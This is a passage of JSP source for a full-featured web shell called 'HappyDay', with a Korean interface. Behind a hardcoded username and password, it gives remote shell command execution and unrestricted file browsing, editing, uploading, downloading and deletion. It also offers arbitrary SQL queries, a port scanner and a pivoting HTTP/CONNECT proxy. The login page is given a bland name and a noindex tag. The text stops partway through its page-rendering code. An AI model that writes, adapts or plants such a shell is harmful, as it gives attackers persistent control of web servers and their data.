<%@page import="java.util.*,java.io.*,java.sql.*,java.util.zip.*,java.net.*,java.text.*,java.nio.file.*,java.nio.file.attribute.*"%>
<%@page pageEncoding="UTF-8"%>
<%!
private static final String APP = "HappyDay", VER = "v3.8.1";
private static final long TIMEOUT = 30000;
private static final String LOGIN_ID = "scorp105", LOGIN_PASS = "tlzbdj12!@";
private static volatile boolean proxyRunning = false;
private static volatile int proxyPort = 5000;
private static ServerSocket proxyServerSocket = null;
private static final ThreadLocal<String> ENC = new ThreadLocal<String>() {
    @Override protected String initialValue() { return "double"; }
};
String h(String s) {
    if (s == null) return "";
    StringBuilder sb = new StringBuilder(s.length());
    for (char c : s.toCharArray()) {
        if (c == '&') { sb.append('&'); sb.append("amp;"); }
        else if (c == '<') { sb.append('&'); sb.append("lt;"); }
        else if (c == '>') { sb.append('&'); sb.append("gt;"); }
        else if (c == '"') { sb.append('&'); sb.append("#34;"); }
        else sb.append(c);
    }
    return sb.toString();
}
String enc(String s) {
    if (s == null) return "";
    String m = ENC.get();
    try {
        if ("none".equals(m)) return s;
        if ("base64".equals(m)) return java.net.URLEncoder.encode(
            java.util.Base64.getUrlEncoder().withoutPadding().encodeToString(s.getBytes("UTF-8")), "UTF-8");
        byte[] b = s.getBytes("UTF-8");
        StringBuilder sb = new StringBuilder(b.length * 3);
        for (byte v : b) sb.append(String.format("%%%02X", v & 0xFF));
        return java.net.URLEncoder.encode(sb.toString(), "UTF-8");
    } catch (Exception e) { return s; }
}
String dec(String s) {
    if (s == null) return null;
    String m = ENC.get(), prev = s;
    try {
        while (true) { String d = java.net.URLDecoder.decode(prev, "UTF-8"); if (d.equals(prev)) break; prev = d; }
        if ("base64".equals(m)) return new String(java.util.Base64.getUrlDecoder().decode(prev), "UTF-8");
        return prev;
    } catch (Exception e) { return prev; }
}
String fs(long n) {
    if (n >= 1073741824L) return String.format("%.1fG", n / 1073741824.0);
    if (n >= 1048576L) return String.format("%.1fM", n / 1048576.0);
    if (n >= 1024L) return String.format("%.1fK", n / 1024.0);
    return n + "B";
}
String[] shellCmd(String cmd) {
    String os = System.getProperty("os.name", "").toLowerCase();
    if (os.contains("win")) return new String[]{"cmd", "/c", cmd};
    if (os.contains("aix")) return new String[]{"/bin/ksh", "-c", cmd};
    return new String[]{"/bin/sh", "-c", cmd};
}
String exec(String cmd, boolean bg) throws Exception {
    StringBuilder sb = new StringBuilder();
    if (cmd == null || cmd.trim().isEmpty()) { sb.append("[err] empty command\n"); return sb.toString(); }
    sb.append("[cmd] ").append(cmd).append("\n");
    if (bg) { Runtime.getRuntime().exec(shellCmd(cmd)); sb.append("[ok] background started\n"); return sb.toString(); }
    final Process p = Runtime.getRuntime().exec(shellCmd(cmd));
    final StringBuilder out = new StringBuilder(), err = new StringBuilder();
    Thread t1 = new Thread() { public void run() {
        try { BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream(), "UTF-8")); String l; while ((l = r.readLine()) != null) out.append(l).append("\n"); r.close(); }
        catch (Exception e) { out.append("[stdout err] ").append(e.getMessage()).append("\n"); }
    }};
    Thread t2 = new Thread() { public void run() {
        try { BufferedReader r = new BufferedReader(new InputStreamReader(p.getErrorStream(), "UTF-8")); String l; while ((l = r.readLine()) != null) err.append(l).append("\n"); r.close(); }
        catch (Exception e) { err.append("[stderr err] ").append(e.getMessage()).append("\n"); }
    }};
    t1.start(); t2.start();
    long start = System.currentTimeMillis(); boolean ok = false; int exitCode = -1;
    while (System.currentTimeMillis() - start < TIMEOUT) { try { exitCode = p.exitValue(); ok = true; break; } catch (IllegalThreadStateException e) { Thread.sleep(50); } }
    if (!ok) { p.destroy(); sb.append("[!] timeout (").append(TIMEOUT / 1000).append("s)\n"); }
    t1.join(2000); t2.join(2000);
    if (err.length() > 0) sb.append("── STDERR ──\n").append(err);
    if (out.length() > 0) sb.append("── STDOUT ──\n").append(out);
    if (out.length() == 0 && err.length() == 0 && ok) sb.append("[ok] no output\n");
    return sb.toString();
}
String posixPerms(File f) {
    try {
        PosixFileAttributes a = Files.readAttributes(f.toPath(), PosixFileAttributes.class);
        Set<PosixFilePermission> p = a.permissions();
        char[] s = new char[10];
        s[0] = f.isDirectory() ? 'd' : (Files.isSymbolicLink(f.toPath()) ? 'l' : '-');
        s[1] = p.contains(PosixFilePermission.OWNER_READ) ? 'r' : '-';
        s[2] = p.contains(PosixFilePermission.OWNER_WRITE) ? 'w' : '-';
        s[3] = p.contains(PosixFilePermission.OWNER_EXECUTE) ? 'x' : '-';
        s[4] = p.contains(PosixFilePermission.GROUP_READ) ? 'r' : '-';
        s[5] = p.contains(PosixFilePermission.GROUP_WRITE) ? 'w' : '-';
        s[6] = p.contains(PosixFilePermission.GROUP_EXECUTE) ? 'x' : '-';
        s[7] = p.contains(PosixFilePermission.OTHERS_READ) ? 'r' : '-';
        s[8] = p.contains(PosixFilePermission.OTHERS_WRITE) ? 'w' : '-';
        s[9] = p.contains(PosixFilePermission.OTHERS_EXECUTE) ? 'x' : '-';
        return new String(s);
    } catch (Exception e) { return (f.isDirectory()?"d":"-")+(f.canRead()?"r":"-")+(f.canWrite()?"w":"-")+"-------"; }
}
String posixOwner(File f) {
    try {
        PosixFileAttributes a = Files.readAttributes(f.toPath(), PosixFileAttributes.class);
        return a.owner().getName() + ":" + a.group().getName();
    } catch (Exception e) { return "?:?"; }
}
String dirNav(String path) {
    String p = new File(path).getParent();
    return "<div style='margin-bottom:6px;'><form method='get' style='display:inline;'><input type='hidden' name='a' value='list'><input type='text' name='d' value='" + h(path) + "' size='60'><input type='submit' value='이동'></form></div>" +
           "<table class='tbl'><tr><th></th><th>Name</th><th>Size</th><th>Modified</th><th>Perm</th><th>Owner</th><th>Action</th></tr>" +
           (p != null ? "<tr><td colspan='7'><a href='?a=list&d=" + enc(p) + "'>[..] 상위폴더</a></td></tr>" : "") +
           "</table>";
}

String listDir(String path, String cwd) throws Exception {
    File d = new File(path).getCanonicalFile();
    path = d.getAbsolutePath();
    if (!d.exists()) return dirNav(path) + "[err] not found: " + h(path);
    if (!d.isDirectory()) return dirNav(path) + "[err] not a dir: " + h(path);
    File[] fs = d.listFiles();
    if (fs == null) return dirNav(path) + "[err] cannot read: " + h(path);
    StringBuilder sb = new StringBuilder();
    boolean w = d.canWrite();
    sb.append("<div style='margin-bottom:6px;display:flex;gap:6px;align-items:center;flex-wrap:wrap;'><form method='get' style='display:inline;'><input type='hidden' name='a' value='list'><input type='text' name='d' value='").append(h(path)).append("' size='40'><input type='submit' value='이동'></form>");
    if (w) {
        sb.append("<form method='get' style='display:inline;' data-tab='tab-list' onsubmit='return ajaxSubmit(this);'><input type='hidden' name='a' value='mkdir'><input type='hidden' name='d' value='").append(enc(path)).append("'><input type='text' name='n' placeholder='새 폴더명' size='12'><input type='submit' value='📁+ 폴더생성'></form>");
        sb.append("<form method='post' enctype='multipart/form-data' style='display:inline;' data-tab='tab-list' onsubmit='return ajaxUpload(this);'><input type='hidden' name='udir' value='").append(h(path)).append("'><input type='file' name='f' style='font-size:10px;max-width:100px;'><input type='submit' value='📤 업로드'></form>");
    } else {
        sb.append("<span style='color:#f85149;font-size:10px;'>쓰기 권한 없음</span>");
    }
    sb.append("</div>");
    sb.append("<form method='get' id='zipForm'><input type='hidden' name='a' value='zipsel'><input type='hidden' name='d' value='").append(enc(path)).append("'>");
    sb.append("<table class='tbl'><tr><th><input type='checkbox' id='allChk' onchange='var c=this.checked;var chk=document.getElementsByName(\"sel\");for(var i=0;i<chk.length;i++)chk[i].checked=c;'></th><th>Name</th><th>Size</th><th>Modified</th><th>Perm</th><th>Owner</th><th>Action</th></tr>");
    if (d.getParent() != null) sb.append("<tr><td colspan='7'><a href='?a=list&d=").append(enc(d.getParent())).append("'>[..] 상위폴더</a></td></tr>");
    Arrays.sort(fs, new Comparator<File>() { public int compare(File a, File b) {
        if (a.isDirectory() == b.isDirectory()) return a.getName().compareToIgnoreCase(b.getName());
        return a.isDirectory() ? -1 : 1;
    }});
    for (File f : fs) {
        String e = enc(f.getAbsolutePath());
        String act = f.isFile() ? "<a href='?a=dl&f=" + e + "'>다운로드</a> " : "";
        act += "<a href='?a=del&f=" + e + "' onclick=\"return confirm('삭제하시겠습니까?')\" style='color:#f85149'>삭제</a>";
        if (f.isFile()) act += " <a href='?a=zip&f=" + e + "'>ZIP</a>";
        sb.append("<tr><td><input type='checkbox' name='sel' value='").append(h(f.getAbsolutePath())).append("'></td><td>");
        sb.append(f.isDirectory() ? "📁 " : "📄 ");
        if (f.isDirectory()) sb.append("<a href='?a=list&d=").append(e).append("'>");
        else if (f.canRead()) sb.append("<a href='?a=edit&f=").append(e).append("'>");
        sb.append(h(f.getName()));
        if (f.isDirectory() || f.canRead()) sb.append("</a>");
        if (f.isFile() && !f.canRead()) sb.append(" <span style='color:#f85149;font-size:10px;'>(permission denied)</span>");
        sb.append("</td><td>").append(f.isDirectory() ? "-" : fs(f.length())).append("</td>");
        sb.append("<td style='white-space:nowrap;'>").append(new java.util.Date(f.lastModified()).toString()).append("</td>");
        sb.append("<td style='font-family:monospace;'>").append(posixPerms(f)).append("</td>");
        sb.append("<td style='font-size:10px;'>").append(h(posixOwner(f))).append("</td>");
        sb.append("<td>").append(act).append("</td></tr>");
    }
    sb.append("</table><div style='margin-top:6px;display:flex;gap:6px;'><input type='submit' value='선택 다운로드 (ZIP)'><button type='button' onclick=\"var chk=document.getElementsByName('sel');for(var i=0;i<chk.length;i++)chk[i].checked=!chk[i].checked;\">반전 선택</button></div></form>");
    return sb.toString();
}
void download(String path, HttpServletResponse res) throws Exception {
    File f = new File(path); if (!f.exists() || !f.isFile()) return;
    res.reset(); res.setContentType("application/octet-stream");
    res.setHeader("Content-Disposition", "attachment;filename=\"" + f.getName() + "\"");
    res.setContentLength((int) f.length());
    FileInputStream in = new FileInputStream(f); OutputStream out = res.getOutputStream();
    byte[] b = new byte[8192]; int n; while ((n = in.read(b)) != -1) out.write(b, 0, n); in.close(); out.flush();
}
void zipDownload(String path, HttpServletResponse res) throws Exception {
    File f = new File(path); if (!f.exists()) return;
    res.reset(); res.setContentType("application/zip"); res.setHeader("Content-Disposition", "attachment;filename=\"download.zip\"");
    ZipOutputStream zo = new ZipOutputStream(res.getOutputStream());
    addZip(f, f.isDirectory() ? f : f.getParentFile(), zo); zo.finish(); zo.flush();
}
void zipSelected(String[] paths, HttpServletResponse res) throws Exception {
    if (paths == null || paths.length == 0) return;
    res.reset(); res.setContentType("application/zip"); res.setHeader("Content-Disposition", "attachment;filename=\"selected.zip\"");
    ZipOutputStream zo = new ZipOutputStream(res.getOutputStream());
    for (String p : paths) {
        File f = new File(p);
        if (f.exists()) { if (f.isDirectory()) addZip(f, f.getParentFile(), zo);
        else { zo.putNextEntry(new ZipEntry(f.getName())); FileInputStream in = new FileInputStream(f); byte[] b = new byte[8192]; int n; while ((n = in.read(b)) != -1) zo.write(b, 0, n); in.close(); zo.closeEntry(); } }
    }
    zo.finish(); zo.flush();
}
void addZip(File f, File root, ZipOutputStream zo) throws Exception {
    if (f.isDirectory()) { for (File c : f.listFiles()) addZip(c, root, zo); return; }
    zo.putNextEntry(new ZipEntry(f.getAbsolutePath().substring(root.getAbsolutePath().length() + 1)));
    FileInputStream in = new FileInputStream(f); byte[] b = new byte[8192]; int n; while ((n = in.read(b)) != -1) zo.write(b, 0, n); in.close(); zo.closeEntry();
}
String mkdir(String parent, String name) {
    if (name == null || name.trim().isEmpty()) return "[err] empty name";
    File d = new File(parent, name.trim());
    if (d.exists()) return "[err] already exists: " + h(d.getAbsolutePath());
    return d.mkdirs() ? "[ok] created: " + h(d.getAbsolutePath()) : "[err] create failed";
}
String delete(String path) {
    File f = new File(path); if (!f.exists()) return "[err] not found: " + h(path);
    if (f.isDirectory()) for (File c : f.listFiles()) delete(c.getAbsolutePath());
    return f.delete() ? "[ok] deleted: " + h(path) : "[err] delete failed: " + h(path);
}
String readFile(String path) throws Exception {
    File f = new File(path); if (!f.exists() || !f.isFile()) return "[err] cannot read";
    StringBuilder sb = new StringBuilder();
    BufferedReader r = new BufferedReader(new InputStreamReader(new FileInputStream(f), "UTF-8"));
    String l; while ((l = r.readLine()) != null) sb.append(l).append("\n"); r.close(); return sb.toString();
}
String saveFile(String path, String content) throws Exception {
    BufferedWriter w = new BufferedWriter(new OutputStreamWriter(new FileOutputStream(path), "UTF-8"));
    w.write(content); w.close();
    return "[ok] saved: " + h(path) + " (" + fs(new File(path).length()) + ")";
}
String upload(HttpServletRequest req) throws Exception {
    String dir = dec(req.getParameter("udir")); if (dir == null) dir = "/tmp";
    String ct = req.getContentType();
    if (ct == null || !ct.toLowerCase().contains("multipart/form-data")) return "[err] not multipart";
    int bIdx = ct.indexOf("boundary="); if (bIdx < 0) return "[err] no boundary";
    String boundaryVal = ct.substring(bIdx + 9).trim();
    if (boundaryVal.startsWith("\"") && boundaryVal.endsWith("\"")) boundaryVal = boundaryVal.substring(1, boundaryVal.length() - 1);
    byte[] bdr = ("--" + boundaryVal).getBytes("ISO-8859-1");
    ServletInputStream sis = req.getInputStream(); byte[] lineBuf = new byte[1024];
    String fname = null; FileOutputStream fos = null;
    while (true) { int len = sis.readLine(lineBuf, 0, lineBuf.length); if (len <= 0 || startsWith(lineBuf, len, bdr)) break; }
    while (true) {
        StringBuilder headerSb = new StringBuilder();
        while (true) { int len = sis.readLine(lineBuf, 0, lineBuf.length); if (len <= 0) break; String line = new String(lineBuf, 0, len, "ISO-8859-1").trim(); if (line.isEmpty()) break; headerSb.append(line).append("\n"); }
        String headers = headerSb.toString(); if (headers.isEmpty()) break;
        if (headers.contains("name=\"udir\"") && !headers.contains("filename=")) skipBody(sis, bdr);
        else if (headers.contains("filename=\"")) {
            int a = headers.indexOf("filename=\"") + 10, z = headers.indexOf('"', a);
            fname = (z > a) ? new File(headers.substring(a, z)).getName() : "upload.dat";
            if (fname.isEmpty()) fname = "upload.dat";
            File outFile = new File(dir, fname); fos = new FileOutputStream(outFile);
            copyUntilBoundary(sis, fos, bdr); fos.close();
            return "[ok] uploaded: " + h(fname) + " -> " + h(dir) + " (" + fs(outFile.length()) + ")";
        } else skipBody(sis, bdr);
    }
    return fname != null ? "[err] empty file" : "[err] no file part found in upload";
}
void skipBody(ServletInputStream sis, byte[] bdr) throws IOException { copyUntilBoundary(sis, null, bdr); }
void copyUntilBoundary(ServletInputStream sis, OutputStream os, byte[] bdr) throws IOException {
    int boundaryPos = 0, boundaryLen = bdr.length;
    while (true) {
        int c = sis.read(); if (c < 0) break;
        if ((byte) c == bdr[boundaryPos]) { boundaryPos++; if (boundaryPos == boundaryLen) break; }
        else { for (int i = 0; i < boundaryPos; i++) if (os != null) os.write(bdr[i]); boundaryPos = 0; if ((byte) c == bdr[0]) boundaryPos = 1; else if (os != null) os.write((byte) c); }
    }
    sis.readLine(new byte[128], 0, 128);
}
boolean startsWith(byte[] buf, int len, byte[] prefix) { if (len < prefix.length) return false; for (int i = 0; i < prefix.length; i++) if (buf[i] != prefix[i]) return false; return true; }
String db(String driver, String url, String user, String pass, String act, String sql) {
    StringBuilder sb = new StringBuilder(); Connection c = null; Statement s = null; ResultSet r = null;
    try {
        Class.forName(driver); c = DriverManager.getConnection(url, user, pass);
        if ("LDB".equals(act)) { DatabaseMetaData m = c.getMetaData();
            sb.append("<b>DB:</b> ").append(m.getDatabaseProductName()).append(" ").append(m.getDatabaseProductVersion()).append("<br><b>Driver:</b> ").append(m.getDriverName()).append("<br><hr>");
            r = m.getTables(null, null, "%", null);
            while (r.next()) sb.append("<b>").append(h(r.getString(3))).append("</b> (").append(r.getString(4)).append(")<br>"); r.close();
        } else if (sql != null && !sql.trim().isEmpty()) { s = c.createStatement();
            if (sql.trim().toLowerCase().startsWith("select")) { r = s.executeQuery(sql); ResultSetMetaData rm = r.getMetaData(); int cols = rm.getColumnCount();
                sb.append("<table class='tbl'><tr>"); for (int i = 1; i <= cols; i++) sb.append("<th>").append(h(rm.getColumnName(i))).append("</th>");
                sb.append("</tr>"); while (r.next()) { sb.append("<tr>"); for (int i = 1; i <= cols; i++) sb.append("<td>").append(h(String.valueOf(r.getString(i)))).append("</td>"); sb.append("</tr>"); } sb.append("</table>");
            } else { int rows = s.executeUpdate(sql); sb.append("[ok] ").append(rows).append(" row(s) affected"); }
        }
    } catch (Exception e) { sb.append("[err] ").append(h(e.toString())); }
    finally { try { if (r != null) r.close(); } catch (Exception e) {} try { if (s != null) s.close(); } catch (Exception e) {} try { if (c != null) c.close(); } catch (Exception e) {} }
    return sb.toString();
}
String scan(String host, int sp, int ep) throws Exception {
    StringBuilder sb = new StringBuilder("Scanning " + h(host) + " : " + sp + "-" + ep + "\n");
    for (int p = sp; p <= ep; p++) { try { Socket so = new Socket(); so.connect(new InetSocketAddress(host, p), 400); so.close(); sb.append("port " + p + " OPEN\n"); } catch (Exception e) {} }
    sb.append("[done]"); return sb.toString();
}
String sysInfo(String os, String user, String cwd) {
    return "<b>OS:</b> " + h(os) + "<br><b>User:</b> " + h(user) + "<br><b>CWD:</b> " + h(cwd)
         + "<br><b>CPU:</b> " + Runtime.getRuntime().availableProcessors()
         + "<br><b>JVM:</b> " + System.getProperty("java.version")
         + "<br><b>Free Mem:</b> " + fs(Runtime.getRuntime().freeMemory())
         + "<br><b>Max Mem:</b> " + fs(Runtime.getRuntime().maxMemory())
         + "<br><b>Proxy:</b> " + (proxyRunning ? "running on port " + proxyPort : "stopped") + "<br>";
}
String proxyAction(String action, int port) {
    synchronized (this) {
        if ("start".equals(action)) {
            if (proxyRunning) return "[!] Proxy already running on port " + proxyPort;
            proxyPort = port; proxyRunning = true; final int p = port;
            new Thread() { public void run() {
                try { proxyServerSocket = new ServerSocket(p);
                    while (proxyRunning) { try { Socket client = proxyServerSocket.accept(); new Thread() { public void run() { handleProxy(client); } }.start(); } catch (Exception e) { if (proxyRunning) e.printStackTrace(); } }
                } catch (Exception e) { proxyRunning = false; }
            }}.start();
            return "[ok] HTTP Proxy started on port " + p;
        }
        proxyRunning = false; try { if (proxyServerSocket != null) proxyServerSocket.close(); } catch (Exception e) {}
        return "[ok] Proxy stopped";
    }
}
void handleProxy(Socket client) {
    try { client.setSoTimeout(30000);
        InputStream ci = client.getInputStream(); OutputStream co = client.getOutputStream();
        byte[] buf = new byte[8192]; int total = 0, n; ByteArrayOutputStream reqBuf = new ByteArrayOutputStream();
        while (total < 65536 && (n = ci.read(buf)) != -1) { reqBuf.write(buf, 0, n); total += n; if (reqBuf.toString("ISO-8859-1").contains("\r\n\r\n")) break; }
        String reqStr = reqBuf.toString("ISO-8859-1"); String[] lines = reqStr.split("\r\n");
        if (lines.length < 1) { client.close(); return; }
        String firstLine = lines[0], method = "", host = ""; int port = 80;
        String[] parts = firstLine.split(" "); if (parts.length >= 2) { method = parts[0]; String urlPart = parts[1];
            if ("CONNECT".equalsIgnoreCase(method)) { int ciIdx = urlPart.indexOf(':'); host = urlPart.substring(0, ciIdx); port = Integer.parseInt(urlPart.substring(ciIdx + 1)); }
            else { if (urlPart.startsWith("http://")) { urlPart = urlPart.substring(7); int slash = urlPart.indexOf('/'); String hp = (slash > 0) ? urlPart.substring(0, slash) : urlPart; int ciIdx = hp.indexOf(':'); if (ciIdx > 0) { host = hp.substring(0, ciIdx); port = Integer.parseInt(hp.substring(ciIdx + 1)); } else { host = hp; port = 80; } } else { for (String l : lines) { if (l.toLowerCase().startsWith("host:")) { host = l.substring(5).trim(); break; } } } } }
        if (host.isEmpty()) { client.close(); return; }
        Socket server = new Socket(host, port); server.setSoTimeout(30000);
        InputStream si = server.getInputStream(); OutputStream so = server.getOutputStream();
        if ("CONNECT".equalsIgnoreCase(method)) { co.write("HTTP/1.0 200 Connection established\r\n\r\n".getBytes()); co.flush();
            Thread t1 = new Thread() { public void run() { try { byte[] b = new byte[4096]; int n; while ((n = ci.read(b)) != -1) so.write(b, 0, n); } catch (Exception e) {} try { server.close(); } catch (Exception e) {} } }; t1.start();
            byte[] b = new byte[4096]; int nn; while ((nn = si.read(b)) != -1) co.write(b, 0, nn); t1.join(2000); client.close(); return; }
        so.write(reqBuf.toByteArray()); so.flush();
        int rn; while ((rn = si.read(buf)) != -1) co.write(buf, 0, rn);
        so.close(); co.close(); server.close(); client.close();
    } catch (Exception e) { try { client.close(); } catch (Exception ee) {} }
}
%>
<%
request.setCharacterEncoding("UTF-8");
session = request.getSession(true);
if (request.getParameter("login") != null && LOGIN_ID.equals(request.getParameter("id")) && LOGIN_PASS.equals(request.getParameter("pw")))
    session.setAttribute("auth", "1");
if (!"1".equals(session.getAttribute("auth"))) {
    out.println("<!DOCTYPE html><html lang='ko'><head><meta charset='UTF-8'><meta name='robots' content='noindex'><title>HappyDay Login</title><style>*{margin:0;padding:0;box-sizing:border-box;}body{background:#0d1117;color:#c9d1d9;font:12px/1.5 'Consolas',monospace;display:flex;justify-content:center;align-items:center;height:100vh;}form{background:#161b22;padding:28px 24px;border-radius:8px;text-align:center;border:1px solid #30363d;}input{background:#0d1117;color:#c9d1d9;border:1px solid #30363d;padding:8px 12px;border-radius:4px;margin:4px 0;display:block;width:220px;font:inherit;}input:focus{outline:none;border-color:#58a6ff;}input[type=submit]{background:#238636;border:none;cursor:pointer;margin-top:10px;font-weight:bold;}input[type=submit]:hover{background:#2ea043;}h3{color:#d2a8ff;margin-bottom:12px;}</style></head><body><form method='post'><h3>HappyDay v1.0</h3><input type='text' name='id' placeholder='ID' autofocus><input type='password' name='pw' placeholder='Password'><input type='submit' name='login' value='Login'></form></body></html>");
    return;
}
String setmode = request.getParameter("setmode"); if (setmode != null) session.setAttribute("enc_mode", setmode);
String mode = (String) session.getAttribute("enc_mode"); if (mode == null) mode = "double"; ENC.set(mode);
String cwd = application.getRealPath("/");
if (cwd == null) cwd = new File(".").getAbsolutePath();
HashMap<String,String> ts = (HashMap<String,String>) session.getAttribute("ts");
if (ts == null) { ts = new HashMap<>(); session.setAttribute("ts", ts); }

// Form state + tab content variables
String cmdVal = "", scanIp = "127.0.0.1", scanSp = "1", scanEp = "1024";
String dbDrv = "com.mysql.jdbc.Driver", dbUrl = "", dbUser = "", dbSql = "";
boolean cmdBg = false;
String a = request.getParameter("a");
String os = System.getProperty("os.name", "?") + " / " + System.getProperty("os.version", "");
String user = System.getProperty("user.name", "?");
String listTabContent = null, cmdTabContent = null, dbTabContent = null, editContent = null;
String scanTabContent = null, proxyTabContent = null, infoTabContent = null;

try {
    if ("cmd".equals(a)) {
        String cmdRaw = request.getParameter("c"), bgRaw = request.getParameter("bg");
        if (cmdRaw != null) {
            cmdVal = dec(cmdRaw); cmdBg = "1".equals(bgRaw);
            cmdTabContent = exec(cmdVal, cmdBg);
            ts.put("cmd_out", cmdTabContent); ts.put("cmd_c", cmdRaw);
            if (bgRaw != null) ts.put("cmd_bg", bgRaw); else ts.remove("cmd_bg");
        } else {
            cmdTabContent = ts.get("cmd_out") != null ? ts.get("cmd_out") : "";
            String sc = ts.get("cmd_c"); if (sc != null) cmdVal = dec(sc);
            cmdBg = "1".equals(ts.get("cmd_bg"));
        }
    } else if (a == null || "list".equals(a)) {
        String dRaw = request.getParameter("d"), d;
        if (dRaw != null) d = dec(dRaw);
        else { String sd = ts.get("list_d"); d = (sd != null) ? dec(sd) : cwd; }
        listTabContent = listDir(d, cwd); ts.put("list_out", listTabContent); ts.put("list_d", enc(d));
    } else if ("dl".equals(a)) { download(dec(request.getParameter("f")), response); return;
    } else if ("zip".equals(a)) { zipDownload(dec(request.getParameter("f")), response); return;
    } else if ("zipsel".equals(a)) {
        String[] sel = request.getParameterValues("sel");
        if (sel == null || sel.length == 0) { String d = dec(request.getParameter("d")); if (d == null) d = cwd; listTabContent = "[err] 선택된 파일이 없습니다.<br>" + listDir(d, cwd); ts.put("list_out", listTabContent); ts.put("list_d", enc(d)); }
        else { zipSelected(sel, response); return; }
    } else if ("del".equals(a)) {
        String f = dec(request.getParameter("f")), parent = (f != null && new File(f).getParent() != null) ? new File(f).getParent() : cwd;
        listTabContent = delete(f) + "<br>" + listDir(parent, cwd);
        ts.put("list_out", listTabContent); ts.put("list_d", enc(parent));
    } else if ("edit".equals(a)) {
        String f = dec(request.getParameter("f"));
        if ("POST".equalsIgnoreCase(request.getMethod())) {
            String parent = (f != null && new File(f).getParent() != null) ? new File(f).getParent() : cwd;
            listTabContent = saveFile(f, request.getParameter("content")) + "<br>" + listDir(parent, cwd);
            ts.put("list_out", listTabContent); ts.put("list_d", enc(parent));
        } else { editContent = readFile(f); }
    } else if ("db".equals(a)) {
        String actRaw = request.getParameter("act"), drRaw = request.getParameter("dr"), urlRaw = request.getParameter("url"),
               uRaw = request.getParameter("u"), pRaw = request.getParameter("p"), sqlRaw = request.getParameter("sql");
        if (actRaw != null) {
            if (drRaw != null) { dbDrv = dec(drRaw); ts.put("db_dr", drRaw); }
            if (urlRaw != null) { dbUrl = dec(urlRaw); ts.put("db_url", urlRaw); }
            if (uRaw != null) { dbUser = dec(uRaw); ts.put("db_u", uRaw); }
            if (sqlRaw != null) { dbSql = dec(sqlRaw); ts.put("db_sql", sqlRaw); }
            dbTabContent = db(dbDrv, dbUrl, dbUser, dec(pRaw), actRaw, dbSql);
            ts.put("db_out", dbTabContent);
        } else {
            String sd = ts.get("db_dr"); if (sd != null) dbDrv = dec(sd);
            String su = ts.get("db_url"); if (su != null) dbUrl = dec(su);
            String suu = ts.get("db_u"); if (suu != null) dbUser = dec(suu);
            String ss = ts.get("db_sql"); if (ss != null) dbSql = dec(ss);
            dbTabContent = ts.get("db_out") != null ? ts.get("db_out") : "";
        }
    } else if ("scan".equals(a)) {
        String ipRaw = request.getParameter("ip"), spRaw = request.getParameter("sp"), epRaw = request.getParameter("ep");
        if (ipRaw != null) {
            scanIp = dec(ipRaw); scanSp = spRaw != null ? spRaw : "1"; scanEp = epRaw != null ? epRaw : "1024";
            scanTabContent = scan(scanIp, Integer.parseInt(scanSp), Integer.parseInt(scanEp));
            ts.put("scan_out", scanTabContent); ts.put("scan_ip", ipRaw); ts.put("scan_sp", scanSp); ts.put("scan_ep", scanEp);
        } else {
            String si = ts.get("scan_ip"); if (si != null) scanIp = dec(si);
            String ss = ts.get("scan_sp"); if (ss != null) scanSp = ss;
            String se = ts.get("scan_ep"); if (se != null) scanEp = se;
            scanTabContent = ts.get("scan_out") != null ? ts.get("scan_out") : "";
        }
    } else if ("mkdir".equals(a)) {
        String md = dec(request.getParameter("d")); if (md == null) md = cwd;
        listTabContent = mkdir(md, dec(request.getParameter("n"))) + "<br>" + listDir(md, cwd);
        ts.put("list_out", listTabContent); ts.put("list_d", enc(md));
    } else if ("up".equals(a)) {
        String ct = request.getContentType(), udirRaw = request.getParameter("udir"), dir = udirRaw != null ? dec(udirRaw) : cwd;
        if (ct != null && ct.toLowerCase().contains("multipart/form-data")) {
            String upResult = upload(request);
            listTabContent = upResult + "<br>" + listDir(dir, cwd);
            ts.put("list_out", listTabContent); ts.put("list_d", enc(dir));
        }
    } else if ("proxy".equals(a)) {
        String pa = request.getParameter("pa"), pp = request.getParameter("pp");
        if (pa != null) {
            int port = (pp != null && !pp.isEmpty()) ? Integer.parseInt(pp) : 5000;
            proxyTabContent = proxyAction(pa, port); ts.put("proxy_out", proxyTabContent);
            if (pp != null) ts.put("proxy_pp", pp);
        } else {
            proxyTabContent = ts.get("proxy_out") != null ? ts.get("proxy_out") : "";
        }
    } else if ("info".equals(a)) {
        infoTabContent = sysInfo(os, user, cwd); ts.put("info_out", infoTabContent);
    } else {
        listTabContent = listDir(cwd, cwd);
    }
} catch (Exception e) {
    String err = "[err] " + h(e.toString());
    for (StackTraceElement st : e.getStackTrace()) err += "\n  at " + st.toString();
    listTabContent = err;
}

// Fill null tab contents from session (restore previous state)
if (listTabContent == null) {
    listTabContent = ts.get("list_out");
    if (listTabContent == null) { String d = ts.get("list_d") != null ? dec(ts.get("list_d")) : cwd; listTabContent = listDir(d, cwd); ts.put("list_out", listTabContent); ts.put("list_d", enc(d)); }
}
if (cmdTabContent == null)  cmdTabContent  = ts.get("cmd_out") != null ? ts.get("cmd_out") : "";
if (dbTabContent == null)   dbTabContent   = ts.get("db_out") != null ? ts.get("db_out") : "";
if (scanTabContent == null) scanTabContent = ts.get("scan_out") != null ? ts.get("scan_out") : "";
if (proxyTabContent == null)proxyTabContent= ts.get("proxy_out") != null ? ts.get("proxy_out") : "";
if (infoTabContent == null) {
    infoTabContent = ts.get("info_out");
    if (infoTabContent == null || infoTabContent.isEmpty()) { infoTabContent = sysInfo(os, user, cwd); ts.put("info_out", infoTabContent); }
}

String activeTab = (a != null) ? a : "list";
if ("zipsel".equals(activeTab) || "del".equals(activeTab) || "edit".equals(activeTab)) activeTab = "list";

// Partial mode (AJAX response)
if ("1".equals(request.getParameter("partial"))) {
    String pa = request.getParameter("a"); if (pa == null) pa = "list";
    String ptitle = "", pbody = "";
    if ("cmd".equals(pa)) {
        ptitle = "💻 Command";
        pbody  = "<form method='post' data-tab='tab-cmd' onsubmit=\"this.c.value=submitEnc(this.c.value);return ajaxSubmit(this);\"><input type='hidden' name='a' value='cmd'><div class='row'><input type='text' name='c' value='" + h(cmdVal) + "' placeholder='netstat -an | grep LISTEN' style='flex:1;min-width:200px;'><label><input type='checkbox' name='bg' value='1' " + (cmdBg ? "checked" : "") + "> 백그라운드</label><input type='submit' value='실행'></div></form>";
        if (!cmdTabContent.isEmpty()) pbody += "<pre>" + cmdTabContent + "</pre>";
    } else if (pa == null || "list".equals(pa) || "zipsel".equals(pa) || "del".equals(pa) || "mkdir".equals(pa) || "up".equals(pa) || ("edit".equals(pa) && "POST".equalsIgnoreCase(request.getMethod()))) {
        ptitle = "📁 File Browser"; pbody = listTabContent;
    } else if ("edit".equals(pa)) {
